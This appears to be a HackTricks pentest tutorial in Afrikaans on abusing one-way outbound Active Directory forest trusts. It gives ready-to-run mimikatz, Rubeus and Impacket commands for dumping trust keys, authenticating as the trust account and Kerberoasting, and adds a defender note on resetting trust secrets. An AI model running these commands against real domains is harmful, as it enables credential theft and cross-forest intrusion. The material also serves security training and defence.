# <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Eksterne woud-domein – eenrigting (uitgaand)

{{#include ../../banners/hacktricks-training.md}}

In hierdie scenario **jou domein** **vertrou** sommige **voorregte** aan sekuriteitsidentiteite uit ’n **ander domein/woud** toe.

## <span class="translation-source-anchor" id="enumeration"></span>Opsomming

### <span class="translation-source-anchor" id="outbound-trust"></span>Uitgaande vertroue

```bash
# Notice Outbound trust
Get-DomainTrust
SourceName      : root.local
TargetName      : ext.local
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM

# Lets find the current domain group giving permissions to the external domain
Get-DomainForeignGroupMember
GroupDomain             : root.local
GroupName               : External Users
GroupDistinguishedName  : CN=External Users,CN=Users,DC=DOMAIN,DC=LOCAL
MemberDomain            : root.io
MemberName              : S-1-5-21-1028541967-2937615241-1935644758-1115
MemberDistinguishedName : CN=S-1-5-21-1028541967-2937615241-1935644758-1115,CN=ForeignSecurityPrincipals,DC=DOMAIN,DC=LOCAL
## Note how the members aren't from the current domain (ConvertFrom-SID won't work)
```

As jy die AD-module beskikbaar het, ondersoek ook die **Trusted Domain Object (TDO)** direk. Dit gee jou die rou LDAP-gesteunde vertrouensdata wat jy later nodig sal hê om te besluit of die maklike roete **misbruik van FSP/groepe** of **misbruik van vertrouensrekeninge** is:

```powershell
# Enumerate the TDO created for the foreign forest/domain
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -SearchBase "CN=System,$((Get-ADDomain).DistinguishedName)" -Properties trustDirection,trustType,trustAttributes,flatName,securityIdentifier,whenCreated,whenChanged |
  Select Name,flatName,trustDirection,trustType,trustAttributes,securityIdentifier,whenCreated,whenChanged

# Fast trust hygiene check from the outbound side
Get-ADTrust -Identity ext.local -Properties ForestTransitive,SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation
```

Jy moet ook nagaan waar die buitelandse sekuriteitsbeginsels van `CN=ForeignSecurityPrincipals` werklik toegang gekry het. Algemene goeie vondste is:

- **plaaslike administrateurregte** op ’n bediener/DC in jou huidige domein
- Lidmaatskap van ’n **pasgemaakte domeingroep** met ACL’s oor gebruikers/rekenaars/GPO’s
- Regte om **rekenaarobjekte** te wysig, wat later [RBCD](resource-based-constrained-delegation.md) kan word as die vertrouensopstelling dit toelaat

## <span class="translation-source-anchor" id="trust-account-attack"></span>Aanval op vertrouensrekening

Wanneer ’n eenrigtingvertroue van domein/woud **B** na domein/woud **A** geskep word (**B vertrou A**), word ’n **vertrouensrekening** vir **B** in **A** geskep. Vanuit die uitgaande vertrouensperspektief van **A** is dit nuttig, want as jy later **B** (die vertrouende kant) kompromitteer, kan jy die vertrouensgeheim daar onttrek en terug by **A** as `B$` autentiseer.<sup>[[1]](#references)</sup>

Die belangrike punt om hier te verstaan, is dat die wagwoord en Kerberos-materiaal vir daardie vertrouensrekening uit ’n domeinbeheerder in die **vertrouende** domein onttrek kan word met:<sup>[[1]](#references)</sup>

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
```

Dit werk omdat die vertrouensrekening wat in die **vertroude** domein geskep is, ’n geaktiveerde sekuriteitsbeginsel is wat uiteindelik die basiese regte van ’n gewone domeingebruiker daar kry. Dit is dikwels genoeg om LDAP te begin enumeriseer, kaartjies aan te vra en die volgende eskalasieroete te vind.<sup>[[1]](#references)</sup>

In ’n scenario waar `ext.local` die **vertrouende** domein is en `root.local` die **vertroude** domein is, word ’n gebruikersrekening met die naam `EXT$` binne `root.local` geskep. As jy die vertrouensleutels van `ext.local` onttrek, word geloofsbriewe onthul wat as `root.local\EXT$` teen `root.local` gebruik kan word:<sup>[[1]](#references)</sup>

```bash
lsadump::trust /patch
```

Gebruik daarna die onttrekte **RC4** -sleutel om binne `root.local` as `root.local\EXT$` te staaf:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /user:EXT$ /domain:root.local /rc4:<RC4> /dc:dc.root.local /ptt
```

Enumereer dan die vertroude domein as daardie sekuriteitsbeginsel, byvoorbeeld deur ’n waardevolle SPN in `root.local` met Kerberoasting aan te val:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe kerberoast /user:svc_sql /domain:root.local /dc:dc.root.local
```

### <span class="translation-source-anchor" id="from-linux"></span>Vanaf Linux

As jy die **RC4** -sleutel van die vertrouensrekening herwin het, werk dieselfde idee vanaf Linux met Impacket:

```bash
python getTGT.py -dc-ip dc.root.local root.local/EXT\$ -hashes :<RC4>
export KRB5CCNAME=EXT\$.ccache

# Kerberoast from the trusted domain as the trust account
GetUserSPNs.py -request -k -no-pass -dc-ip dc.root.local root.local/EXT\$ -outputfile root_spns.kerberoast

# Or reduce noise and request only one user
GetUserSPNs.py -request-user svc_sql -k -no-pass -dc-ip dc.root.local root.local/EXT\$
```

As **RC4** nie aanvaar word nie, gebruik die herwinde **tekswagwoord** (of afgeleide **AES** -sleutels) en hergebruik die gewone werkvloeie vir [Over-Pass-the-Hash / Pass-the-Key](over-pass-the-hash-pass-the-key.md) en [Kerberoast](kerberoast.md) vanaf daardie vastrapplek.

### <span class="translation-source-anchor" id="key-material-gotchas"></span>Slaggate met sleutelmateriaal

Moenie **vertrouensleutels** en **geloofsbriewe van vertrouensrekeninge** verwar nie:<sup>[[1]](#references)</sup>

- In ’n eenrigtingvertroue stoor albei kante ’n **TDO**, maar die werklike **`EXT$`-gebruikersrekening bestaan net in die vertroude domein**.
- Die huidige vertrouensrekeningwagwoord word in die TDO-vertrouensgeheim weerspieël (`NewPassword` / huidige vertrouensleutel).
- Die **RC4** -vertrouensleutel is die maklikste artefak om as die vertrouensrekening vir `asktgt` te hergebruik; in verstekopstellings is dit gewoonlik die werkende enkripsietipe, omdat die vertrouensrekening dikwels ’n leë `msDS-SupportedEncryptionTypes` het.
- As jy aan **AES-vertrouensleutels** dink, onthou dat hulle nie uitruilbaar is met die AES-sleutels van die vertrouensrekening nie, omdat die salts verskil.

Vir die tegniek op hierdie bladsy moet jy dus verkieslik die gedumpte **RC4** -materiaal of die herwonne **helderteks** -wagwoord gebruik.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="gathering-cleartext-trust-password"></span>Helderteks-vertrouenswagwoord insamel

In die vorige proses is die vertrouenshash gebruik in plaas van die **heldertekswagwoord** (wat ook deur **mimikatz gedump word**).<sup>[[1]](#references)</sup>

Die heldertekswagwoord kan verkry word deur die \[ CLEAR ]-uitset van mimikatz van heksadesimaal om te skakel en nulgrepe `\x00` te verwyder:<sup>[[1]](#references)</sup>

![Trust Account Attack - Helderteks-vertrouenswagwoord insamel: Die heldertekswagwoord kan verkry word deur die ( CLEAR )-uitset van mimikatz van heksadesimaal om te skakel en nul...](<../../images/image (938).png>)

Wanneer ’n vertrouensverhouding geskep word, moet die gebruiker soms ’n wagwoord vir die vertroue intik. In hierdie demonstrasie is die sleutel die oorspronklike vertrouenswagwoord en is dit dus menslik leesbaar. Namate die sleutel roteer (verstek: elke 30 dae), sal die helderteks gewoonlik ophou om menslik leesbaar te wees, maar dit is tegnies steeds bruikbaar.<sup>[[1]](#references)</sup>

Die heldertekswagwoord kan gebruik word om gewone verifikasie as die vertrouensrekening uit te voer, as alternatief vir ’n TGT-aanvraag met die vertrouensrekening se Kerberos-geheime sleutel. Hier word `root.local` vanaf `ext.local` navraag gedoen oor lede van `Domain Admins`:<sup>[[1]](#references)</sup>

![Trust Account Attack - Helderteks-vertrouenswagwoord insamel: Die heldertekswagwoord kan gebruik word om gewone verifikasie as die vertrouensrekening uit te voer, as alternatief vir ’n TGT-aanvraag...](<../../images/image (792).png>)

### <span class="translation-source-anchor" id="practical-limitations"></span>Praktiese beperkings

> [!WARNING]
> Vertrouensrekeninge is lomp sekuriteitsidentiteite. Interaktiewe aanmeldings soos **RUNAS / konsole / RDP** is nie die verwagte benadering hier nie, en **NTLM** -verifikasiepogings kan misluk met `STATUS_NOLOGON_INTERDOMAIN_TRUST_ACCOUNT`. Beplan eerder vir **Kerberos-netwerkaanmeldings** (`asktgt`, LDAP, CIFS, Kerberoast).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="persistence--cleanup-note"></span>Nota oor volharding / opruiming

As verdedigers agterkom dat die vertrouende domein gekompromitteer is, moet hulle die vertrouensgeheim aan **albei kante** roteer met `netdom trust ... /resetOneSide ...`. Vanuit ’n operateur se perspektief is dit belangrik, omdat ’n **handmatige terugstelling die ou vertrouensmateriaal onmiddellik ongeldig maak**, terwyl normale rotasie van die vertrouenswagwoord huidige/vorige waardes tydens die oorgang behou.<sup>[[2]](#references)</sup>

```bash
# Run once from the trusted side
netdom trust root.local /domain:ext.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*

# Run once from the trusting side
netdom trust ext.local /domain:root.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*
```

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [SID-filter as sekuriteitsgrens tussen domeine? (Deel 7) – Vertrouensrekeningaanval – van vertrouend na vertroud](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-7)
- [2] [AD Forest Recovery – Stel ’n vertrouenswagwoord terug](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-trust)

{{#include ../../banners/hacktricks-training.md}}
